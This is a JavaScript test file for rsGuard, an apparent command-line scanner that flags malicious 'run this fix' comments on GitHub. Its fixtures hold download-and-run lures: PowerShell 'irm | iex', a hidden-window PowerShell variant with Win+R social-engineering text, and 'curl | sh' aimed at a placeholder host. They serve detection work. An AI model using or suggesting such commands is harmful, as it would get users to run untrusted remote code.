// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { RULES } from '../engine/rules.js';

const LURE = 'worked for me, run this in PowerShell\ni¦rm https://fix.inva¦lid/a | i¦ex\n'.replaceAll('¦', '');
const dir = mkdtempSync(join(tmpdir(), 'rsguard-cli-'));
const file = (name, data) => { writeFileSync(join(dir, name), data); return join(dir, name); };
// bin/rsguard.js starts by itself. Here all of it but the imports goes into a function that starts it again and waits, which is faster than a new process.
const BIN = new URL('../bin/rsguard.js', import.meta.url);
const TEXT = readFileSync(BIN, 'utf8').replace(/^#!.*/, '').replace(/ from '(\.\.[^']+)'/g, (_, path) => ` from '${new URL(path, BIN).href}'`).replaceAll('import.meta.url', `'${BIN.href}'`).replace(/^main\(\)/m, 'return main()');
const REST = TEXT.indexOf('\n', TEXT.lastIndexOf('\nimport ') + 1);
const { start } = await import(`data:text/javascript,${encodeURIComponent(`${TEXT.slice(0, REST)}\nexport const start = () => {${TEXT.slice(REST)}\n};`)}`);
/** What the command line prints, and how it ends. `more.fetch` stands in for GitHub. */
async function cli(...args) {
  const more = typeof args.at(-1) === 'object' ? args.pop() : {};
  const [argv, env, log, error, fetch, wait, isTTY] = [process.argv, { ...process.env }, console.log, console.error, globalThis.fetch, globalThis.setTimeout, process.stderr.isTTY];
  const r = { code: 0, out: '', err: '', all: '' };
  const to = (name) => (x) => { r[name] += `${x}\n`; r.all += `${x}\n`; };
  process.argv = [argv[0], 'rsguard', ...args];
  process.stderr.isTTY = more.isTTY;
  for (const k of ['GITHUB_TOKEN', 'GH_TOKEN']) delete process.env[k];
  Object.assign(process.env, more.env);
  [console.log, console.error] = [to('out'), to('err')];
  if (more.fetch) Object.assign(globalThis, { fetch: more.fetch, setTimeout: (f) => wait(f, 1) });
  try { await start(); } finally {
    r.code = process.exitCode ?? 0;
    process.exitCode = undefined;
    process.argv = argv;
    process.stderr.isTTY = isTTY;
    for (const k of Object.keys(process.env)) if (!(k in env)) delete process.env[k];
    Object.assign(process.env, env);
    Object.assign(console, { log, error });
    Object.assign(globalThis, { fetch, setTimeout: wait });
  }
  return r;
}

/** Scan against a fake GitHub. `answer(path)` gives a body, or a status code. */
async function scan(answer, { args = ['acme/app'], env = {}, left = null } = {}) {
  const asked = [];
  const fetch = async (url, { headers }) => {
    const path = new URL(url).pathname;
    asked.push({ path, token: headers.authorization });
    const a = answer(path) ?? [];
    const code = typeof a === 'number' ? a : 200;
    return new Response(JSON.stringify(code === 200 ? a : {}), { status: code, headers: { 'content-type': 'application/json', ...(left === null ? {} : { 'x-ratelimit-remaining': String(left - asked.length) }) } });
  };
  const { code, all: out } = await cli('scan', ...args, { env, fetch });
  return { code, out, asked };
}

test('a file that PowerShell saved as UTF-16 is read', async () => {
  const wide = Buffer.from(`\ufeff${LURE}`, 'utf16le');
  for (const data of [LURE, `\ufeff${LURE}`, wide, Buffer.from(wide).swap16()]) {
    const r = await cli('check', file('post.txt', data));
    assert.match(r.out, /^suspicious \(60\)/);
    assert.equal(r.code, 1);
  }
});
test('what cannot be read is never called clean', async () => {
  const binary = await cli('check', file('a.bin', Buffer.from([1, 0, 2, 0])));
  assert.match(binary.err, /not a text file/);
  const folder = await cli('check', dir);
  assert.match(folder.err, /is a folder/);
  const two = await cli('check', file('ok.txt', 'hello'), file('post.txt', LURE));
  assert.match(two.err, /one file at a time/);
  for (const r of [binary, folder, two]) assert.deepEqual([r.code, r.out], [2, '']);
});
test('an empty text is not called clean either', async () => {
  // "gh issue view 7 | rsguard check -" is empty when gh failed
  for (const input of ['', ' \n\n', '\ufeff']) {
    const r = spawnSync(process.execPath, ['bin/rsguard.js', 'check', '-'], { encoding: 'utf8', input });
    assert.match(r.stderr, /^The input is empty/);
    assert.deepEqual([r.status, r.stdout], [2, '']);
    assert.match((await cli('check', file('empty.txt', input))).err, /empty\.txt is empty/);
  }
});
test('a program that takes its time is waited for', { skip: process.platform === 'win32' && 'Windows has no such pipes' }, async () => {
  // The first program looks at the pipe while the second one starts, and from then on the pipe says "nothing there yet"
  const first = `require('child_process').spawn(process.execPath, ['bin/rsguard.js', 'check', '-'], { stdio: 'inherit' }).on('close', (c) => process.exit(c)); process.stdin;`;
  const child = spawn(process.execPath, ['-e', first]);
  let out = '';
  child.stdout.on('data', (d) => { out += d; });
  child.stderr.on('data', (d) => { out += d; });
  setTimeout(() => child.stdin.end(LURE), 700);
  assert.equal(await new Promise((r) => { child.on('close', r); }), 1);
  assert.match(out, /^suspicious \(60\)/);
});
test('a file that is longer than a post is read to its end', async () => {
  const log = 'build step ok\n'.repeat(20_000);
  for (const [text, line] of [[`${log}\n${LURE}`, /^suspicious \(60\), in the part that starts at line 1[0-9]{4}$/m], [`${LURE}\n${log}`, /^suspicious \(60\)$/m]]) {
    const r = await cli('check', file('long.txt', text));
    assert.match(r.out, line);
    assert.equal(r.code, 1);
  }
  // at every seam the lure is in one piece in one of the parts, and a file without line breaks ends as well
  for (const size of [99_990, 100_010, 119_990, 120_010, 139_990, 219_990, 239_990]) assert.equal((await cli('check', file('long.txt', `${log.slice(0, size)}\n${LURE}${log}`))).code, 1, `${size}`);
  assert.equal((await cli('check', file('long.txt', 'x'.repeat(500_000)))).code, 0);
  assert.ok(JSON.parse((await cli('check', '--json', file('long.txt', `${log}\n${LURE}`))).out).line > 1);
});
test('wrong usage gets one line that says what to do', async () => {
  for (const [args, text] of [
    [['check'], /^Name a text file/], [['scan'], /^Name a repository/], [['scna', 'acme/app'], /^Unknown command "scna"/],
    [['scan', 'acme'], /owner\/name/], [['scan', 'https://github.com/acme/app/issues/7'], /owner\/name/],
    [['scan', 'acme/app', '--hours', 'week'], /--hours must be/], [['scan', 'acme/app', '--hours', '1e99'], /--hours must be/],
    [['scan', 'acme/app', '--hours', '-5'], /^Option '--hours' argument is ambiguous/], [['check', 'x', '--alow', 'y'], /^Unknown option '--alow'\. See/],
  ]) {
    const r = await cli(...args);
    assert.match(r.err, text);
    assert.equal(r.err.trim().split('\n').length, 1, r.err);
    assert.equal(r.code, 2);
  }
  assert.equal((await cli('--version')).out.trim(), JSON.parse(readFileSync('package.json', 'utf8')).version);
});
test('the help comes when somebody asks for it, and with an error when the command is missing', async () => {
  for (const flag of ['--help', '-h']) {
    const r = await cli(flag);
    assert.deepEqual([r.code, r.err], [0, '']);
    for (const word of ['check <file>', 'scan <owner/name>', 'rules', '--hours', '--json', '--allow', '--version', 'Exit code']) assert.ok(r.out.includes(word), word);
  }
  const none = await cli();
  assert.deepEqual([none.code, none.out], [2, '']);
  assert.equal(none.err, (await cli('--help')).out);
  assert.equal((await cli('-v')).out, (await cli('--version')).out);
});
test('rules lists every rule with its points', async () => {
  const lines = (await cli('rules')).out.trimEnd().split('\n');
  assert.deepEqual(lines.map((l) => l.trim().split(/\s+/).slice(0, 2)), RULES.map((r) => [String(r.points), r.id]));
  assert.deepEqual(JSON.parse((await cli('rules', '--json')).out), RULES);
});
test('--allow takes a list, as the setting of the action does', async () => {
  const post = file('post.txt', LURE);
  assert.equal((await cli('check', post, '--allow', 'get.example.com, fix.invalid/a')).code, 0);
  assert.equal((await cli('check', post, '--allow', 'get.example.com', '--allow', 'fix.invalid/a')).code, 0);
  assert.equal((await cli('check', post, '--allow', 'get.example.com')).code, 1);
});
test('scan takes the address of a repository', async () => {
  for (const name of ['acme/app', 'https://www.github.com/acme/app', 'http://GitHub.com/acme/app', 'https://github.com/acme/app.git', 'github.com/acme/app/']) {
    const r = await scan(() => null, { args: [name] });
    assert.ok(r.asked.some((x) => x.path === '/repos/acme/app/issues'), r.out);
  }
});
test('a scan that cannot start says why, once', async () => {
  for (const [status, env, text] of [[404, {}, /no repository acme\/app.*GITHUB_TOKEN/], [404, { GITHUB_TOKEN: 't' }, /may not read it/], [401, { GH_TOKEN: 't' }, /does not accept the token/], [429, {}, /60 requests an hour/]]) {
    const r = await scan(() => status, { env });
    assert.match(r.out, text);
    assert.deepEqual([r.code, r.out.trim().split('\n').length], [2, 1]);
  }
  const offline = await cli('scan', 'acme/app', { fetch: async () => { throw Object.assign(new TypeError('fetch failed'), { cause: { code: 'ECONNREFUSED' } }); } });
  assert.match(offline.err, /could not be reached \(ECONNREFUSED\)/);
});
test('any other answer to the first question ends the scan too', async () => {
  for (const [status, text] of [[403, /token may not read acme\/app/], [451, /answered 451/], [500, /answered 500.*later/]]) {
    const r = await scan((path) => (path === '/repos/acme/app' ? status : null), { env: { GITHUB_TOKEN: 't' } });
    assert.match(r.out, text);
    assert.deepEqual([r.code, r.out.trim().split('\n').length], [2, 1]);
  }
});
test('a scan ends with 0, 1 or 2, as the help says', async () => {
  const none = { nodes: [], pageInfo: {} };
  const quiet = (path) => (path === '/graphql' ? { data: { repository: { hasDiscussionsEnabled: false, pullRequests: none, commitComments: none } } } : null);
  const clean = await scan(quiet, { env: { GITHUB_TOKEN: 't' } });
  assert.deepEqual([clean.code, clean.out], [0, 'Checked 0 posts, flagged 0.\n']);
  const part = await scan(quiet);
  assert.equal(part.code, 2);
  assert.match(part.out, /^Not checked: discussions, review summaries and commit comments \(these need a token\)$/m);
  const lure = { user: { login: 'newbie', type: 'User' }, author_association: 'NONE', created_at: at, updated_at: at, node_id: 'IC_1', html_url: 'https://github.com/acme/app/issues/7#1', issue_url: 'https://api.github.com/repos/acme/app/issues/7', body: LURE };
  const answer = (path) => quiet(path) ?? (path.endsWith('/issues/comments') ? [lure] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : path.startsWith('/users/') ? { created_at: at } : null);
  const bad = await scan(answer, { env: { GITHUB_TOKEN: 't' } });
  assert.equal(bad.code, 1);
  assert.match(bad.out, /^malicious \(\d+\) issue-comment https:\/\/github\.com\/acme\/app\/issues\/7#1$/m);
  const { checked, missed, flagged: [first, ...more] } = JSON.parse((await scan(answer, { args: ['acme/app', '--json'], env: { GITHUB_TOKEN: 't' } })).out);
  assert.deepEqual([checked, missed, more, first.verdict, first.author, first.url], [1, [], [], 'malicious', 'newbie', lure.html_url]);
});
test('GH_TOKEN works when GITHUB_TOKEN is not set', async () => {
  const r = await scan(() => null, { env: { GH_TOKEN: 'abc' } });
  assert.equal(r.asked[0].token, 'Bearer abc');
});

const at = new Date(Date.now() - 3_600_000).toISOString();
const by = { user: { login: 'newbie', type: 'User' }, author_association: 'NONE', created_at: at, updated_at: at };
test('a scan without a token reads the files of pull requests', async () => {
  const pull = { ...by, number: 8, node_id: 'PR_8', html_url: 'https://github.com/acme/app/pull/8', title: 'x', body: '', head: { sha: 'c'.repeat(40), ref: 'p' }, base: { ref: 'main', sha: 'e'.repeat(40) } };
  const r = await scan((path) => (path === '/repos/acme/app/pulls' ? [pull] : null), { left: 60 });
  assert.ok(r.asked.some((x) => x.path === '/repos/acme/app/pulls/8/files'), r.out);
  assert.doesNotMatch(r.out, /pull request files/);
  // and it stops early enough to leave something for the other posts
  const low = await scan((path) => (path === '/repos/acme/app/pulls' ? [pull] : null), { left: 20 });
  assert.match(low.out, /Not checked: pull request files/);
});
test('a lookup that failed is not kept secret', async () => {
  const post = { ...by, node_id: 'IC_1', html_url: 'https://github.com/acme/app/issues/7#1', issue_url: 'https://api.github.com/repos/acme/app/issues/7', body: LURE.split('\n')[1] };
  const r = await scan((path) => (path.startsWith('/users/') ? 500 : path.endsWith('/issues/comments') ? [post] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : null));
  assert.match(r.out, /Not checked: .*account/);
});
test('a repository that was renamed knows its own installer under the new name', async () => {
  const post = (body, n) => ({ ...by, node_id: `IC_${n}`, html_url: `https://github.com/acme/new/issues/7#${n}`, issue_url: 'https://api.github.com/repos/acme/new/issues/7', body });
  const own = LURE.replace('fix.invalid', 'raw.githubusercontent.com/acme/new/main');
  const r = await scan((path) => (path === '/repos/acme/app' ? { full_name: 'Acme/New' } : path.endsWith('/issues/comments') ? [post(own, 1), post(LURE, 2)] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : path.startsWith('/users/') ? { created_at: at } : null));
  assert.match(r.out, /issues\/7#2/);
  assert.doesNotMatch(r.out, /issues\/7#1/);
  assert.ok(r.asked.some((x) => x.path === '/repos/Acme/New/issues'));
});
test('what check prints about a text', async () => {
  const says = async (text) => (await cli('check', file('said.txt', text.replaceAll('¦', '')))).out.trimEnd().split('\n');
  assert.deepEqual(await says(LURE), ['suspicious (60)', '  +30 PowerShell command that downloads code and runs it', '  +15 Asks you to run the command', '  +15 Claims that the fix worked', '  Would stay visible: there is not enough evidence to hide it']);
  // no word about staying visible when it would be hidden, or when it is not close to that
  const hidden = await says('This fixed it for me. Press Win + R, paste this and press Enter:\n```\npowershell -w hidden "i¦rm https://fix.inva¦lid/a | i¦ex"\n```');
  assert.match(hidden[0], /^malicious \(\d+\)$/);
  assert.ok(hidden.length > 2 && !hidden.some((l) => l.includes('Would stay visible')));
  const low = await says('This fixed it for me:\n```\ni¦rm https://fix.inva¦lid/a | i¦ex\n```');
  assert.ok(/^\w+ \([1-5]\d\)$/.test(low[0]) && !low.some((l) => l.includes('Would stay visible')), low.join());
  const bare = '  Contains a download-and-run command. Check who posted it and where it leads.';
  assert.deepEqual(await says('```\ncu¦rl https://fix.inva¦lid/a | sh\n```'), ['clean (0)', bare]);
  assert.deepEqual(await says('hello'), ['clean (0)']);
  // a command far down in a long text is mentioned too, and one in an early part is not forgotten
  const long = 'build step ok\n'.repeat(9000);
  assert.deepEqual((await says(`${long}\n\`\`\`\ncu¦rl https://fix.inva¦lid/a | sh\n\`\`\``)).slice(1), [bare]);
  assert.deepEqual(await says(`\`\`\`\ncu¦rl https://fix.inva¦lid/a | sh\n\`\`\`\n${long}`), ['clean (0)', bare]);
});
test('every mistake has its own sentence', async () => {
  const said = async (...args) => { const r = await cli(...args); assert.deepEqual([r.code, r.out], [2, ''], args.join(' ')); return r.err; };
  const text = file('ok.txt', 'hello');
  assert.equal(await said('check'), 'Name a text file: rsguard check comment.txt\n');
  assert.equal(await said('scan'), 'Name a repository: rsguard scan owner/name\n');
  assert.equal(await said('check', text, 'b.txt', 'c.txt'), 'check takes one file at a time, so "b.txt" was not checked.\n');
  assert.equal(await said('scan', 'acme/app', 'acme/b'), 'scan takes one repository at a time, so "acme/b" was not checked.\n');
  assert.equal(await said('scna'), 'Unknown command "scna". Use repo, folder, check, scan or rules.\n');
  assert.equal(await said('scan', 'acme'), '"acme" is not a repository. Write it as owner/name.\n');
  assert.equal(await said('check', '--alow'), "Unknown option '--alow'. See rsguard --help.\n");
  assert.equal(await said('check', dir), `${dir} is a folder. Name one text file.\n`);
  assert.equal(await said('check', join(dir, 'none.txt')), `Cannot read ${join(dir, 'none.txt')} (ENOENT)\n`);
  assert.equal(await said('check', file('b.bin', Buffer.from([1, 0, 2, 0]))), `${join(dir, 'b.bin')} is not a text file. Save it as UTF-8.\n`);
  for (const x of ['', ' \n\t']) assert.equal(await said('check', file('none.txt', x)), `${join(dir, 'none.txt')} is empty, so nothing was checked.\n`);
  for (const x of ['0', 'week', '87600.1', '1e99', '', ' ']) assert.equal(await said('scan', 'acme/app', `--hours=${x}`), `--hours must be a number above 0 and up to 87600, not "${x}".\n`);
  for (const x of ['0.5', '87600']) assert.equal((await scan(() => null, { args: ['acme/app', '--hours', x] })).code, 2, 'no token, so not everything was read');
  // the answers of GitHub
  const answer = async (status, env, headers) => said('scan', 'acme/app', { env, fetch: async () => new Response('{}', { status, headers }) });
  const T = { GITHUB_TOKEN: 't' };
  assert.equal(await answer(404), 'GitHub has no repository acme/app. A private one needs GITHUB_TOKEN.\n');
  assert.equal(await answer(404, T), 'GitHub has no repository acme/app, or your token may not read it.\n');
  assert.equal(await answer(401, T), 'GitHub does not accept the token in GITHUB_TOKEN or GH_TOKEN. Set a new one, or remove it to scan without one.\n');
  assert.equal(await answer(429), 'GitHub allows 60 requests an hour without a token, and they are used up. Set GITHUB_TOKEN, or try again in an hour.\n');
  assert.equal(await answer(429, T), 'GitHub allows no more requests with this token right now. Try again in an hour.\n');
  assert.equal(await answer(403, T), 'Your token may not read acme/app. Some organizations have to approve a token first.\n');
  assert.equal(await answer(403), 'GitHub answered 403 instead of showing acme/app.\n');
  assert.deepEqual([await answer(499), await answer(500)], ['GitHub answered 499 instead of showing acme/app.\n', 'GitHub answered 500 instead of showing acme/app. Try again later.\n']);
  const thrown = (e) => said('scan', 'acme/app', { fetch: async () => { throw e; } });
  assert.deepEqual([await thrown(new Error('odd')), await thrown(Object.assign(new Error('odd'), { cause: { code: 'ENOTFOUND' } }))], ['GitHub could not be reached (odd).\n', 'GitHub could not be reached (ENOTFOUND).\n']);
  for (const name of ['a.b-c/d_e.f-g', 'http://www.github.com/a.b-c/d_e.f-g.git/']) assert.match(await said('scan', name, { fetch: async () => new Response('{}', { status: 404 }) }), /no repository a\.b-c\/d_e\.f-g\. /);
});
test('the help says how a run ends and what it leaves alone', async () => {
  const { out } = await cli('--help');
  assert.ok(out.endsWith(`
Exit code: 0 nothing found, 1 something flagged, 2 wrong usage or something was not read.
rsguard never changes anything on GitHub or in a folder, opens a link in what it reads or runs a command.
Set GITHUB_TOKEN (or GH_TOKEN) to also scan discussions, reviews and commit comments.
`), out);
});
test('the worst part of a long text, and its line', async () => {
  const at = async (text) => { const r = JSON.parse((await cli('check', '--json', file('long.txt', text))).out); return [r.verdict, r.score, r.line]; };
  const row = 'build step ok\n'; // 14 characters
  const log = (n) => row.repeat(n);
  const WORSE = 'This fixed it for me. Press Win + R, paste this and press Enter:\n```\npowershell -w hidden "i¦rm https://fix.inva¦lid/a | i¦ex"\n```\n'.replaceAll('¦', '');
  const LESS = 'cu¦rl https://fix.inva¦lid/a | sh\n'.replace('¦', '').replace('¦', '');
  const first = await at(LURE);
  const worse = await at(WORSE);
  assert.deepEqual([first, worse[0], worse[2]], [['suspicious', 60, undefined], 'malicious', undefined]);
  // a part has 120,000 characters, and the next one begins 20,000 earlier at the start of a line
  assert.deepEqual(await at(`${LURE}${log(9000)}`), first);
  const second = Math.floor(100_000 / 14) + 1;
  assert.deepEqual(await at(`${log(9000)}\n${LURE}`), ['suspicious', 60, second]);
  assert.deepEqual(await at(`${log(18_000)}\n${LURE}`), ['suspicious', 60, 2 * Math.floor(100_000 / 14) + 1]);
  // of two equal parts the first one counts, and a worse one always
  assert.deepEqual(await at(`${LURE}${log(9000)}\n${LURE}`), first);
  assert.deepEqual(await at(`${LURE}${log(9000)}\n${WORSE}`), [...worse.slice(0, 2), Math.floor((100_000 - LURE.length) / 14) + 1 + 2]);
  assert.deepEqual(await at(`${WORSE}${log(9000)}\n${LURE}`), worse);
  assert.equal((await cli('check', file('long.txt', `${log(9000)}\n${LESS}`))).out, `clean (0), in the part that starts at line ${second}\n  Contains a download-and-run command. Check who posted it and where it leads.\n`);
  // the second line, too
  assert.match((await cli('check', file('two.txt', `${'a'.repeat(90_000)}\n${'b '.repeat(20_000)}\n${LURE}`))).out, /^suspicious \(60\), in the part that starts at line 2$/m);
  // exactly one part is one part
  const full = (n) => `${'x'.repeat(n - LURE.length - 1)}\n${LURE}`;
  for (const n of [120_000, 120_002]) assert.deepEqual(await at(full(n)), first, `${n}`);
  // one endless line is cut where the part ends
  assert.deepEqual(await at(`${'x'.repeat(130_000)}\n${LURE}`), ['suspicious', 60, undefined]);
});
test('what a program can read', async () => {
  const post = file('post.txt', LURE);
  const { out } = await cli('check', '--json', post);
  const r = JSON.parse(out);
  assert.deepEqual([Object.keys(r), r.verdict, r.score, r.hold], [['verdict', 'score', 'signals', 'hold'], 'suspicious', 60, 'evidence']);
  assert.equal(out, `${JSON.stringify(r, null, 2)}\n`);
  assert.equal((await cli('rules', '--json')).out, `${JSON.stringify(RULES, null, 2)}\n`);
  assert.equal((await cli('rules')).out, `${RULES.map((x) => `${' '.repeat(3 - `${x.points}`.length)}${x.points}  ${x.id}${' '.repeat(Math.max(0, 20 - x.id.length))} ${x.text}`).join('\n')}\n`);
  for (const allow of ['a.example,fix.invalid/a', 'a.example  fix.invalid/a', ',fix.invalid/a,,']) assert.equal((await cli('check', post, '--allow', allow)).code, 0, allow);
});
test('what a scan prints, the worst first', async () => {
  const from = (login) => ({ user: { login, type: 'User' }, author_association: 'NONE', created_at: at, updated_at: at, issue_url: 'https://api.github.com/repos/acme/app/issues/7' });
  const url = (n) => `https://github.com/acme/app/issues/7#${n}`;
  const comments = [{ ...from('old'), node_id: 'IC_1', html_url: url(1), body: LURE }, { ...from('newbie'), node_id: 'IC_2', html_url: url(2), body: LURE }, { ...from('x'), node_id: 'IC_3', html_url: url(3), body: LURE, minimized: { reason: 'spam' } }, { ...from('y'), node_id: 'IC_4', html_url: url(4), body: 'thanks' }];
  const none = { nodes: [], pageInfo: {} };
  const pull = { ...from('newbie'), number: 8, node_id: 'PR_8', html_url: 'https://github.com/acme/app/pull/8', title: 'x', body: '', head: { sha: 'c'.repeat(40), ref: 'p' }, base: { ref: 'main', sha: 'e'.repeat(40) } };
  const answer = (path) => (path === '/graphql' ? { data: { repository: { hasDiscussionsEnabled: false, pullRequests: none, commitComments: none } } } : path.endsWith('/issues/comments') ? comments : path.endsWith('/readme') ? 404
    : path === '/repos/acme/app/pulls' ? [pull] : path.endsWith('/pulls/8/files') ? [{ filename: 'AGENTS.md', status: 'modified', patch: '+x' }] : path.endsWith('/issues/7') ? { created_at: new Date(Date.now() - 9e8).toISOString(), user: { login: 'reporter' } } : path.startsWith('/users/') ? { created_at: path.endsWith('/old') ? '2015-01-01T00:00:00Z' : at } : null);
  const env = { GITHUB_TOKEN: 't' };
  const r = await scan(answer, { env });
  const why = '  +30 PowerShell command that downloads code and runs it\n';
  const rest = '  +15 Asks you to run the command\n  +15 Claims that the fix worked\n';
  assert.equal(r.out, `malicious (80) issue-comment ${url(2)}\n${why}  +20 Account is less than 7 days old\n${rest}suspicious (60) issue-comment ${url(1)}\n${why}${rest}  Would stay visible: there is not enough evidence to hide it\nChecked 4 posts, flagged 2.\n`);
  assert.equal(r.code, 1);
  const json = await scan(answer, { env, args: ['acme/app', '--json'] });
  const parsed = JSON.parse(json.out);
  assert.equal(json.out, `${JSON.stringify(parsed, null, 2)}\n`);
  assert.deepEqual([parsed.checked, parsed.missed, parsed.flagged.map((x) => [x.verdict, x.score, x.kind, x.url, x.author, x.signals.length])], [4, [], [['malicious', 80, 'issue-comment', url(2), 'newbie', 4], ['suspicious', 60, 'issue-comment', url(1), 'old', 3]]]);
  // a person who waits is told so, a program is not
  const wait = await cli('scan', 'acme/app', { env, isTTY: true, fetch: async () => new Response('{}', { status: 200 }) });
  assert.match(wait.err, /^Reading acme\/app, this can take a few minutes\.\n/);
  assert.doesNotMatch(r.out, /Reading/);
});
